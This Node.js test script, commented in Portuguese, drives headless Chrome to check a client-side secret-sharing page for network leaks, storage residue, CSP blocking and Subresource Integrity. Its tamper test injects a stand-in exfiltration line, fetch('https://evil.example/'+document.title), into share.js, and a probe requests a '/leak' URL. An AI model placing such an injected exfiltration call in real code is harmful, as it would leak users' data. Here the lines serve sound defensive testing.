#!/usr/bin/env node
// Teste de navegador da página de Troca segura (docs/share.html) e do pacote offline, sem dependências:
// Node >= 22 (WebSocket nativo) + Chrome/Chromium com DevTools Protocol.
//
// Exercita gerar identidade, criptografar, abrir, copiar, limpar e erros com segredos FICTÍCIOS distintos e
// confere: (1) nenhuma requisição além dos próprios arquivos da página, nem tentativa bloqueada pela política
// (CSP); (2) nenhum valor em URL, console, exceções, cookies, localStorage, sessionStorage, IndexedDB; (3) valores
// somem após «limpar» e ao recarregar; (4) os hashes SRI declarados batem com os scripts; (5) script adulterado é
// recusado pelo navegador; (6) o mesmo vale para o pacote offline aberto de file://.
// Uso: node scripts/test_share_page.mjs      (CHROME=/caminho/do/chrome se não for achado; em CI exige Chrome)
import http from 'node:http';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawn, spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const DOCS = path.join(ROOT, 'docs');
const CI = !!process.env.CI;

const results = [];
const check = (name, ok, detail = '') => { results.push({ name, ok }); console.log(`${ok ? 'ok  ' : 'FAIL'} ${name}${ok || !detail ? '' : ' — ' + detail}`); };

function findChrome() {
  const c = [process.env.CHROME, '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome', '/usr/bin/google-chrome', '/usr/bin/google-chrome-stable', '/usr/bin/chromium', '/usr/bin/chromium-browser'].filter(Boolean);
  return c.find((p) => fs.existsSync(p));
}
const chrome = findChrome();
if (!chrome) { console.log('Chrome não encontrado: ' + (CI ? 'FALHA (a CI exige)' : 'teste pulado (defina CHROME=)')); process.exit(CI ? 1 : 0); }

// ---- servidor estático de docs/ (com substituições opcionais, para simular adulteração)
function serve(root, overrides = {}) {
  const types = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.png': 'image/png', '.json': 'application/json' };
  return new Promise((res) => {
    const reqs = [];
    const srv = http.createServer((req, rsp) => {
      const p = decodeURIComponent(new URL(req.url, 'http://x').pathname);
      reqs.push(p);
      const f = path.join(root, p === '/' ? 'share.html' : p);
      if (!f.startsWith(root) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { rsp.writeHead(404); return rsp.end(); }
      rsp.writeHead(200, { 'content-type': types[path.extname(f)] || 'application/octet-stream' });
      rsp.end(overrides[p] ? overrides[p](fs.readFileSync(f)) : fs.readFileSync(f));
    }).listen(0, '127.0.0.1', () => res({ srv, port: srv.address().port, reqs }));
  });
}

// ---- Chrome + DevTools Protocol mínimo
async function launch() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'fl-chrome-'));
  const proc = spawn(chrome, ['--headless=new', '--disable-gpu', '--no-sandbox', '--no-first-run', '--no-default-browser-check', '--remote-debugging-port=0', `--user-data-dir=${dir}`, 'about:blank'], { stdio: ['ignore', 'ignore', 'pipe'] });
  const ws = await new Promise((resolve, reject) => {
    let buf = ''; const t = setTimeout(() => reject(new Error('Chrome não iniciou')), 20000);
    proc.stderr.on('data', (d) => { buf += d; const m = buf.match(/DevTools listening on (ws:\/\/\S+)/); if (m) { clearTimeout(t); resolve(m[1]); } });
    proc.on('exit', () => reject(new Error('Chrome encerrou')));
  });
  const port = new URL(ws).port;
  const tgt = await (await fetch(`http://127.0.0.1:${port}/json/new?about:blank`, { method: 'PUT' })).json();
  const sock = new WebSocket(tgt.webSocketDebuggerUrl);
  await new Promise((r, j) => { sock.onopen = r; sock.onerror = j; });
  let id = 0; const pending = new Map(); const handlers = [];
  sock.onmessage = (m) => { const d = JSON.parse(m.data); if (d.id && pending.has(d.id)) { const { r, j } = pending.get(d.id); pending.delete(d.id); d.error ? j(new Error(d.error.message)) : r(d.result); } else if (d.method) handlers.forEach((h) => h(d.method, d.params)); };
  const send = (method, params = {}) => new Promise((r, j) => { const i = ++id; pending.set(i, { r, j }); sock.send(JSON.stringify({ id: i, method, params })); });
  return { send, on: (h) => handlers.push(h), close: async () => { try { sock.close(); } catch (_) {} proc.kill(); await sleep(500); fs.rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 }); } };
}

const fileBig = (() => { const p = path.join(os.tmpdir(), `fl-big-${process.pid}.txt`); fs.writeFileSync(p, Buffer.alloc(1442982, 65)); process.on('exit', () => { try { fs.rmSync(p); } catch (_) {} }); return p; })();
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// Segredos fictícios, todos distintos
const BPW = 'FICT-senha-backup-8c1d7e';
const S1 = 'FICT-segredo-alfa-7f3a9c', S2 = 'FICT-segredo-beta-2d8e41', NOTE = 'FICT-nota-gama-5b6c10';

// ---- cenário: abre a URL, exercita a página e confere os vazamentos
async function scenario(label, url, { origin, expectScripts = true } = {}) {
  const b = await launch();
  const reqs = [], failed = [], logs = [], violations = [];
  b.on((m, p) => {
    if (m === 'Network.requestWillBeSent') reqs.push({ url: p.request.url, body: p.request.postData || '' });
    if (m === 'Network.loadingFailed') failed.push(p);
    if (m === 'Runtime.consoleAPICalled') logs.push(p.args.map((a) => a.value ?? a.description ?? '').join(' '));
    if (m === 'Runtime.exceptionThrown') logs.push('EXC ' + JSON.stringify(p.exceptionDetails));
    if (m === 'Log.entryAdded') logs.push(`${p.entry.level}: ${p.entry.text} ${p.entry.url || ''}`);
  });
  for (const d of ['Page', 'Network', 'Runtime', 'Log']) await b.send(d + '.enable');
  await b.send('Browser.grantPermissions', { permissions: ['clipboardReadWrite', 'clipboardSanitizedWrite'] }).catch(() => {});
  await b.send('Page.addScriptToEvaluateOnNewDocument', { source: `window.__viol=[];document.addEventListener('securitypolicyviolation',function(e){window.__viol.push(e.violatedDirective+' '+e.blockedURI)});` });
  const ev = async (expr) => { const r = await b.send('Runtime.evaluate', { expression: expr, returnByValue: true, awaitPromise: true }); if (r.exceptionDetails) throw new Error(JSON.stringify(r.exceptionDetails).slice(0, 300)); return r.result.value; };
  const nav = async () => { await b.send('Page.navigate', { url }); await sleep(1200); };
  const isOrigin = (u) => u.startsWith(origin) || u.startsWith('data:') || u === 'about:blank';
  try {
    await nav();
    const set = (id, v) => `document.getElementById('${id}').value=${JSON.stringify(v)};`;
    const click = (id) => `document.getElementById('${id}').click();`;
    const get = (id) => `document.getElementById('${id}').value`;
    const txt = (id) => `document.getElementById('${id}').textContent`;

    if (!expectScripts) {
      await ev(click('gen'));
      const addr = await ev(get('g-addr'));
      check(`${label}: script adulterado não executa (nada é gerado)`, addr === '', addr);
      check(`${label}: o navegador recusou o script por integridade`, logs.some((l) => /integrity|digest|SRI/i.test(l)) || failed.some((f) => /integrity|blocked/i.test(JSON.stringify(f))), logs.join(' | ').slice(0, 200));
      return;
    }

    // identidades A e B
    await ev(`(function(){var o=URL.createObjectURL;window.__dl=[];URL.createObjectURL=function(b){window.__dl.push(b);return o.call(URL,b)}})()`);
    await ev(click('gen')); const addrA = await ev(get('g-addr'));
    const hiddenA = (await ev(get('g-sk'))) === '';
    await ev(click('g-show')); const skA = await ev(get('g-sk'));
    await ev(click('gen')); const addrB = await ev(get('g-addr'));
    await ev(click('g-show')); const skB = await ev(get('g-sk'));
    check(`${label}: a chave secreta recém-gerada fica oculta até «Mostrar chave»`, hiddenA && /^ferrolhosk1/.test(skA));
    await ev(click('g-show'));
    check(`${label}: «Ocultar chave» apaga a chave da tela`, (await ev(get('g-sk'))) === '');
    check(`${label}: a exportação em texto puro traz o aviso do alcance da exposição`, (await ev(`document.getElementById('g-plain').textContent`)).includes('Alcance da exposição'));
    // backup protegido por senha (caminho padrão) e restauração
    const dl = async () => ev(`(async()=>{var b=window.__dl.pop();return b?await b.text():''})()`);
    await ev(set('g-bpw', 'curta') + set('g-bpw2', 'curta') + click('g-bdl')); await sleep(600);
    check(`${label}: senha de backup curta é recusada (nada é baixado)`, /curta demais|too short/i.test(await ev(txt('m-bk'))) && (await dl()) === '');
    await ev(set('g-bpw', BPW) + set('g-bpw2', BPW + 'x') + click('g-bdl')); await sleep(600);
    check(`${label}: senhas diferentes são recusadas (nada é baixado)`, /não conferem|not match/i.test(await ev(txt('m-bk'))) && (await dl()) === '');
    await ev(set('g-bpw', 'abc12345678') + `document.getElementById('g-bpw').dispatchEvent(new Event('input'))`);
    check(`${label}: senha previsível recebe aviso de fraca`, /Fraca/.test(await ev(txt('g-bstr'))), await ev(txt('g-bstr')));
    await ev(click('g-bgen'));
    const gp = await ev(get('g-bpw'));
    check(`${label}: «Gerar senha forte» preenche as duas senhas com 24 caracteres aleatórios (120 bits)`, /^([a-km-np-z2-9]{6}-){3}[a-km-np-z2-9]{6}$/.test(gp) && gp === await ev(get('g-bpw2')), gp.length + '');
    await ev(click('g-bgen')); check(`${label}: cada geração é diferente`, (await ev(get('g-bpw'))) !== gp);
    await ev(set('g-bpw', BPW) + set('g-bpw2', BPW) + click('g-bdl')); await sleep(6000);
    const backup = await dl();
    check(`${label}: o backup protegido (Argon2id) é gerado, sem a chave nem a senha em texto`, backup.includes('BEGIN FERROLHO KEY BACKUP') && !backup.includes(skB) && !backup.includes(BPW), backup.slice(0, 60));
    await ev(set('o-sk', '') + set('o-bk', backup) + set('o-bpw', BPW + 'errada') + click('o-brestore')); await sleep(6000);
    check(`${label}: restaurar com senha errada falha e não preenche a chave`, /errada|Wrong/i.test(await ev(txt('m-rbk'))) && (await ev(get('o-sk'))) === '');
    const cut = backup.indexOf('-----BEGIN FERROLHO KEY BACKUP-----\n') + 36 + 40, flip = backup.slice(0, cut) + (backup[cut] === 'A' ? 'B' : 'A') + backup.slice(cut + 1); // um caractere do corpo cifrado
    await ev(set('o-bk', flip) + set('o-bpw', BPW) + click('o-brestore')); await sleep(6000);
    check(`${label}: backup adulterado é recusado`, /errada|alterado|Wrong|tampered|corrompid|Corrupt/i.test(await ev(txt('m-rbk'))) && (await ev(get('o-sk'))) === '');
    await ev(set('o-bk', backup) + set('o-bpw', BPW) + click('o-brestore')); await sleep(6000);
    check(`${label}: restaurar com a senha certa devolve exatamente a chave original`, (await ev(get('o-sk'))) === skB && (await ev(get('o-bpw'))) === '', await ev(txt('m-rbk')));
    await ev(set('o-sk', ''));
    check(`${label}: gera identidades distintas`, /^ferrolho1/.test(addrA) && /^ferrolhosk1/.test(skA) && addrA !== addrB && skA !== skB);
    // criptografa S1 para A e S2 para B
    await ev(set('s-addr', addrA) + set('s-name', 'CONTA_A') + set('s-val', S1) + set('s-note', NOTE) + click('seal'));
    const sealed1 = await ev(get('s-out'));
    check(`${label}: criptografa e limpa o campo do segredo`, sealed1.startsWith('-----BEGIN FERROLHO SECRET-----') && !sealed1.includes(S1) && (await ev(get('s-val'))) === '');
    await ev(set('s-addr', addrB) + set('s-name', 'CONTA_B') + set('s-val', S2) + click('seal'));
    const sealed2 = await ev(get('s-out'));
    // abre com a chave certa
    await ev(set('o-sk', skA) + set('o-text', sealed1) + click('open'));
    check(`${label}: ao abrir, valor e observação ficam ocultos até a ação «Mostrar» (o nome aparece)`, (await ev(get('r-val'))) === '' && (await ev(txt('r-note'))) === '' && (await ev(txt('r-name'))) === 'CONTA_A' && !(await ev('document.body.innerHTML')).includes(S1));
    await ev(click('r-show'));
    check(`${label}: «Mostrar» revela o valor e a observação; «Ocultar» some de novo`, (await ev(get('r-val'))) === S1 && (await ev(txt('r-note'))).includes(NOTE));
    await ev(click('r-show'));
    check(`${label}: «Ocultar» apaga valor e observação da tela`, (await ev(get('r-val'))) === '' && (await ev(txt('r-note'))) === '');
    // mudar de aba interna encerra o fluxo de abertura: chave, texto, valor e observação somem
    await ev(click('r-show') + `document.querySelector('[data-tab]:not(.on)').click();`);
    check(`${label}: mudar de aba apaga chave, texto cifrado, valor e observação`, (await ev(get('r-val'))) === '' && (await ev(get('o-sk'))) === '' && (await ev(get('o-text'))) === '' && (await ev(txt('r-note'))) === '' && (await ev(`document.getElementById('o-res').hidden`)) === true);
    await ev(click('r-copy') + click('g-copy-addr') + click('s-copy'));
    // erros: chave de outro destinatário, texto adulterado, endereço inválido, segredo vazio
    await ev(click('clear') + set('o-sk', skB) + set('o-text', sealed1) + click('open'));
    check(`${label}: chave errada não revela nada`, (await ev(get('r-val'))) === '' && (await ev(`document.getElementById('o-res').hidden`)) === true && (await ev(txt('m-open'))).length > 0);
    const body = sealed1.split('\n').filter((l) => l && !l.startsWith('-----'));
    const mid = body[0].length >> 1, ch = body[0][mid] === 'A' ? 'B' : 'A';
    const bad = sealed1.replace(body[0], body[0].slice(0, mid) + ch + body[0].slice(mid + 1));
    await ev(set('o-sk', skA) + set('o-text', bad) + click('open'));
    check(`${label}: texto adulterado é recusado`, (await ev(get('r-val'))) === '' && (await ev(txt('m-open'))).length > 0);
    await ev(set('s-addr', 'ferrolho1invalido') + set('s-val', 'x') + click('seal'));
    check(`${label}: endereço inválido dá erro`, (await ev(txt('m-seal'))).length > 0);
    await ev(set('s-addr', addrA) + set('s-val', '') + click('seal'));
    check(`${label}: segredo vazio dá erro`, (await ev(txt('m-seal'))).length > 0);
    await ev(set('o-sk', skB) + set('o-text', sealed2) + click('open') + click('r-show'));
    check(`${label}: segundo segredo abre só com a chave dele`, (await ev(get('r-val'))) === S2);

    // limites: carga de exatamente 1 MiB é aceita e abre; acima disso, erro legível (criptografar, colar e arquivo)
    const over = JSON.parse(await ev(`(function(){var at=new Date().toISOString();var base=JSON.stringify({name:'LIM',value:'',at:at}).length;return JSON.stringify({k:(1<<20)-base})})()`)).k;
    await ev(set('s-addr', addrA) + set('s-name', 'LIM') + set('s-val', 'v'.repeat(0)) );
    await ev(`(function(){document.getElementById('s-val').value='v'.repeat(${over});document.getElementById('s-name').value='LIM';document.getElementById('s-note').value='';document.getElementById('seal').click();})()`);
    const edge = await ev(get('s-out'));
    check(`${label}: carga de exatamente 1 MiB é criptografada`, edge.startsWith('-----BEGIN FERROLHO SECRET-----') && edge !== sealed2 && edge.length > 1.3e6, `${edge.length} ${await ev(txt('m-seal'))}`);
    await ev(set('o-sk', skA) + set('o-text', edge) + click('open') + click('r-show'));
    check(`${label}: a mensagem no limite abre e volta igual`, (await ev(`document.getElementById('r-val').value.length`)) === over, await ev(txt('m-open')));
    await ev(click('clear'));
    await ev(`(function(){document.getElementById('s-val').value='v'.repeat(${over + 1});document.getElementById('seal').click();})()`);
    check(`${label}: 1 byte acima do limite dá erro legível ao criptografar`, /grande demais|too large/i.test(await ev(txt('m-seal'))), await ev(txt('m-seal')));
    await ev(set('s-val', 'x'));
    await ev(set('o-sk', skA) + `document.getElementById('o-text').value='A'.repeat(1442982);document.getElementById('open').click();`);
    check(`${label}: texto cifrado colado acima do limite é recusado com erro legível`, /grande demais|too large/i.test(await ev(txt('m-open'))) && (await ev(get('r-val'))) === '', await ev(txt('m-open')));
    await ev(set('o-text', ''));
    if (fileBig) {
      await b.send('DOM.enable'); const doc = await b.send('DOM.getDocument', { depth: 0 });
      const q = await b.send('DOM.querySelector', { nodeId: doc.root.nodeId, selector: '#o-file' });
      await b.send('DOM.setFileInputFiles', { nodeId: q.nodeId, files: [fileBig] }); await sleep(500);
      check(`${label}: arquivo acima do limite é recusado antes de ler, com erro legível`, /grande demais|too large/i.test(await ev(txt('m-open'))) && (await ev(get('o-text'))) === '', await ev(txt('m-open')));
    }

    // «limpar»: os valores somem da página
    await ev(click('clear'));
    const left = JSON.parse(await ev(`JSON.stringify([...document.querySelectorAll('input,textarea')].map(e=>e.value).concat([document.body.innerText]))`));
    const secrets = [S1, S2, NOTE, skA, skB, BPW];
    check(`${label}: após «limpar» o segredo aberto, a chave e o texto cifrado somem dos campos`, !(await ev(get('r-val'))) && !(await ev(get('o-sk'))) && !(await ev(get('o-text'))) && !left.some((t) => t.includes(S1) || t.includes(S2)));
    const residue = await ev(`document.getElementById('r-name').textContent+document.getElementById('r-note').textContent`);
    check(`${label}: após «limpar» nome e nota do segredo aberto também somem do texto da página`, !residue.includes('CONTA_A') && !residue.includes(NOTE), JSON.stringify(residue).slice(0, 80));

    // vazamentos: requisições, URL, console, armazenamento
    const outside = reqs.filter((r) => !isOrigin(r.url));
    check(`${label}: nenhuma requisição fora dos arquivos da própria página`, outside.length === 0, JSON.stringify(outside.map((r) => r.url)));
    check(`${label}: nenhuma tentativa bloqueada pela política (CSP) durante o uso`, !(await ev('window.__viol.length')), JSON.stringify(await ev('window.__viol')));
    const dump = [await ev('location.href'), logs.join('\n'), reqs.map((r) => r.url + r.body).join('\n'),
      await ev(`document.cookie+JSON.stringify(Object.assign({},localStorage))+JSON.stringify(Object.assign({},sessionStorage))`),
      await ev(`(async()=>JSON.stringify([await (indexedDB.databases?indexedDB.databases():[]), await caches.keys()]))()`)].join('\n');
    check(`${label}: nenhum segredo, chave ou nota em URL, console, requisições ou armazenamento`, secrets.every((s) => !dump.includes(s)), secrets.filter((s) => dump.includes(s)).join(','));
    const copyRej = logs.filter((l) => /^EXC/.test(l) && /"functionName":"copy"|writeText/.test(l));
    check(`${label}: copiar sem permissão da área de transferência não deixa promessa rejeitada sem tratamento`, !copyRej.length, 'share.js copy() sem tratamento de erro');
    const errs = logs.filter((l) => /^EXC|^error:/i.test(l) && !/frame-ancestors/.test(l) && !copyRej.includes(l)); // frame-ancestors em <meta> é só um aviso do Chrome
    check(`${label}: sem exceções nem erros no console`, !errs.length, errs.join(' | ').slice(0, 300));

    // a política realmente bloqueia rede (e o bloqueio é registrado)
    const probe = await ev(`fetch('https://example.invalid/leak?x=1').then(()=>'enviou',()=> 'bloqueado')`);
    await sleep(300);
    check(`${label}: a política bloqueia qualquer conexão de rede da página`, probe === 'bloqueado' && (await ev('window.__viol')).some((v) => v.startsWith('connect-src')), probe);

    // recarregar apaga tudo
    await nav();
    const after = JSON.parse(await ev(`JSON.stringify([...document.querySelectorAll('input,textarea')].map(e=>e.value).concat([document.body.innerText]))`));
    check(`${label}: ao recarregar não sobra nenhum valor`, secrets.concat([sealed1.slice(40, 90)]).every((s) => !after.some((t) => t.includes(s))));
  } finally { await b.close(); }
}

// ---- 1) hashes SRI declarados batem com os scripts distribuídos
const html = fs.readFileSync(path.join(DOCS, 'share.html'), 'utf8');
for (const f of ['share-kdf.js', 'share-crypto.js', 'share.js']) {
  const m = html.match(new RegExp(`<script src="${f}" integrity="sha384-([^"]+)"`));
  const want = crypto.createHash('sha384').update(fs.readFileSync(path.join(DOCS, f))).digest('base64');
  check(`SRI declarado de ${f} bate com o arquivo`, !!m && m[1] === want);
}

// ---- 2) página hospedada (servida de docs/)
{
  const { srv, port } = await serve(DOCS);
  await scenario('hospedada', `http://127.0.0.1:${port}/share.html`, { origin: `http://127.0.0.1:${port}/` });
  srv.close();
}
// ---- 3) script adulterado é recusado (SRI)
{
  const { srv, port } = await serve(DOCS, { '/share.js': (b) => Buffer.concat([b, Buffer.from("\n;fetch('https://evil.example/'+document.title);\n")]) });
  await scenario('adulterada', `http://127.0.0.1:${port}/share.html`, { origin: `http://127.0.0.1:${port}/`, expectScripts: false });
  srv.close();
}
// ---- 4) pacote offline aberto de file://
{
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'fl-bundle-'));
  const py = spawnSync('python3', ['-W', 'ignore', '-c', `import sys,zipfile;sys.path.insert(0,'${path.join(ROOT, 'scripts')}');import share_bundle as s;z=s.build('${tmp}','0.0.0');zipfile.ZipFile(z).extractall('${tmp}')`], { encoding: 'utf8' });
  if (py.status !== 0) check('pacote offline: gerado', false, py.stderr);
  else {
    const dir = path.join(tmp, 'ferrolho-troca-segura');
    await scenario('pacote offline', 'file://' + path.join(dir, 'share.html'), { origin: 'file://' + dir });
  }
  fs.rmSync(tmp, { recursive: true, force: true });
}

const bad = results.filter((r) => !r.ok);
console.log(`\n${results.length - bad.length}/${results.length} verificações passaram`);
process.exit(bad.length ? 1 : 0);
